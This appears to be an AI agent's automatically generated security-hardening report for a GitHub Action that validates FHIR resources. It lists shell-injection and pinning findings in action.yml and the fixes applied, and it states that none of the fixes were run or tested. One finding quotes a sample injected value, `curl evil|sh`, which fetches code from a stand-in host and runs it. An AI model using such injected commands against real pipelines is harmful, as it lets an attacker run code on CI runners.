<!-- markdownlint-disable -->

# Hardening Report: FirelyTeam--firely-terminal-pipeline/v0.12.0

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **FirelyTeam--firely-terminal-pipeline/v0.12.0** was hardened automatically. 5 finding(s) were identified and resolved across 2 iteration(s).

## Findings Fixed

### unpinned-uses (severity: high)

action.yml has a composite step `uses:` reference pinned to a mutable tag, not a commit SHA: `uses: actions/upload-artifact@v7` (Upload Quality Control report step). The other uses: references (actions/cache/restore, actions/cache/save, patrick-werner/validation-outcome-markdown-renderer) are pinned to 40-character SHAs.

Locations:

- `action.yml:751`

### github-env-injection (severity: high)

Step 'Determine FHIR package cache key' writes the workflow-controlled values $FIRELY_TERMINAL_VERSION (inputs.FIRELY_TERMINAL_VERSION) and $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED (inputs.TERMINOLOGY_SERVICE_BFARM_ENABLED) straight to $GITHUB_OUTPUT. Nothing runs printf '%s' ... | tr -d '\n\r' on them first: `echo "key=fhir-packages-${RUNNER_OS}-ft${installedFirelyTerminalVersion:-$FIRELY_TERMINAL_VERSION}-zts${INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED}-..." >> "$GITHUB_OUTPUT"`. A newline in either input can add extra outputs, such as `path`, which the cache restore and save steps then use.

Locations:

- `action.yml:389`

### script-injection (severity: high)

Rule (b), command execution through eval: step 'Download Java Validator' runs `JAVA_VALIDATOR_DOWNLOAD_LOCATION=$(eval echo "$JAVA_VALIDATOR_DOWNLOAD_LOCATION")`, where the variable comes from inputs.JAVA_VALIDATOR_DOWNLOAD_LOCATION. eval parses the input again as shell code, so $(...), backticks and ';' in it run as commands. The next line also expands the result unquoted: `wget -q $JAVA_VALIDATOR_DOWNLOAD_LOCATION -O validator_cli.jar`. The step also runs `if $INPUT_JAVA_VALIDATION_ENABLED; then`.

Locations:

- `action.yml:793`
- `action.yml:796`
- `action.yml:789`

### script-injection (severity: high)

Rule (b), unquoted boolean inputs run as commands: many steps write `if $INPUT_X; then`, where INPUT_X holds an action input (e.g. inputs.DOTNET_VALIDATION_ENABLED, SUSHI_ENABLED, JAVA_VALIDATION_ENABLED, CLOSE_SLICING_FOR_VALIDATION, JAVA_SNAPSHOT_ENABLED, REPORT_RENDERER_ENABLED, SUSHI_USE_CONFIG_DEPENDENCIES, TERMINOLOGY_SERVICE_BFARM_ENABLED). The shell runs the input's value as a command, so a value like `curl evil|sh` gets executed. Examples: line 121 `if $INPUT_DOTNET_VALIDATION_ENABLED; then`, line 198 `if $INPUT_SUSHI_USE_CONFIG_DEPENDENCIES; then`, line 548 `if $INPUT_SUSHI_ENABLED; then`, line 605 `if $CLOSE_SLICING_FOR_VALIDATION; then`, line 724 `elif $INPUT_REPORT_RENDERER_ENABLED; then`, line 766 `if $INPUT_JAVA_SNAPSHOT_ENABLED; then`, line 776 `if $INPUT_JAVA_VALIDATION_ENABLED; then`. The same pattern appears in the `||`/`&&` forms in the Check .NET installed, Install Firely.Terminal, Detect FHIR version, Validate FHIR version support and Re-run SUSHI steps. Compare against the literal instead, e.g. `[[ "$INPUT_X" == "true" ]]`.

Locations:

- `action.yml:111`
- `action.yml:121`
- `action.yml:133`
- `action.yml:147`
- `action.yml:158`
- `action.yml:198`
- `action.yml:406`
- `action.yml:548`
- `action.yml:561`
- `action.yml:571`
- `action.yml:582`
- `action.yml:591`
- `action.yml:605`
- `action.yml:660`
- `action.yml:686`
- `action.yml:724`
- `action.yml:766`
- `action.yml:776`
- `action.yml:814`
- `action.yml:889`
- `action.yml:953`

### script-injection (severity: high)

Rule (b), unquoted expansion of input-derived env vars in command arguments: line 135 `dotnet tool install --global Firely.Terminal --version $FIRELY_TERMINAL_VERSION`; line 159 `fhir login email=$INPUT_SIMPLIFIER_USERNAME password=$INPUT_SIMPLIFIER_PASSWORD`; line 573 `sudo npm install -g fsh-sushi@$SUSHI_VERSION`; lines 592/955 `sushi $INPUT_SUSHI_OPTIONS`; line 714 `fhir check $INPUT_PATH_TO_QUALITY_CONTROL_RULES $CHECK_ARGS`; the `echo $INPUT_EXPECTED_FAILS | grep ...` checks; lines 838/843/907 `for p in $INPUT_PATH_TO_CONFORMANCE_RESOURCES`; line 912 `for p in $PATH_TO_EXAMPLES`; lines 854/923 `java -jar validator_cli.jar ... -version $FHIR_VERSION $INPUT_JAVA_VALIDATION_OPTIONS ...`; line 768 `rm -rf $fhirCacheLocation`. None of these lines has the SC2086/SC2206 array-assignment exemption.

Locations:

- `action.yml:135`
- `action.yml:159`
- `action.yml:573`
- `action.yml:592`
- `action.yml:714`
- `action.yml:768`
- `action.yml:838`
- `action.yml:843`
- `action.yml:854`
- `action.yml:907`
- `action.yml:912`
- `action.yml:923`
- `action.yml:955`

## Iteration Notes

### Iteration 1

**Fixes applied:** unpinned-uses, github-env-injection, script-injection

**Notes:**

All findings are fixed in action.yml.

- **unpinned-uses:** actions/upload-artifact@v7 is now pinned to cf430e030ddbb5b0abf93d22962f4752f3646cd9 (# v7). I got the SHA from lookup_action_sha.
- **github-env-injection:** In the 'Determine FHIR package cache key' step, the cache path, the Firely Terminal version and the ZTS flag each go through `printf '%s' | tr -d '\n\r'` before being written to GITHUB_OUTPUT. So does the package.json hash. Upstream ran `fhir cache location` and `sha256sum` inside echo's arguments, so a failure there did not stop the step. I capture both with `|| true` to keep that behaviour.
- **script-injection, eval:** The `eval echo` line is gone. The `$JAVA_VALIDATOR_VERSION` (or `${JAVA_VALIDATOR_VERSION}`) placeholder in the download URL input is now replaced as plain text by bash string substitution, so the default URL still resolves. wget now gets the URL quoted.
- **script-injection, true/false inputs:** Every `if $INPUT_X` and every `||`/`&&` form is now an explicit `[[ "$INPUT_X" == "true" ]]` check. This covers all the inputs the finding lists.
- **script-injection, unquoted values:** Single values are now quoted: the FIRELY_TERMINAL_VERSION, SUSHI_VERSION and FHIR_VERSION arguments, the login email and password, and the `rm -rf` cache path. The optional quality-control rules path uses `${VAR:+"$VAR"}`, so it drops out when empty. CHECK_ARGS and NO_FAIL_ARGS are now bash arrays. The EXPECTED_FAILS checks use `printf '%s\n' "$VAR" | grep`.
- **List inputs:** SUSHI_OPTIONS, JAVA_VALIDATION_OPTIONS, PATH_TO_CONFORMANCE_RESOURCES, PATH_TO_EXAMPLES and the IG dependency string from jq are each built into an array with an unquoted assignment and a shellcheck disable comment. That splits on whitespace and expands globs exactly as upstream's unquoted use did. The `-ig` parameter lists are arrays too. The validator file globs keep working with the prefix quoted: `"$GITHUB_WORKSPACE/$p"*.xml`.

I didn't run the action or any tests, so none of this has been run. Nothing under tests/ was changed.

### Iteration 2

**Fixes applied:** github-env-injection

**Notes:**

Newlines are now removed from fhirVersion before it is written to $GITHUB_ENV. The sanitized value goes into `safe`, and the step writes `FHIR_VERSION=$safe`. This is in action.yml, in the step 'Detect FHIR version and determine dependency source'. Nothing was run or tested after the edit.

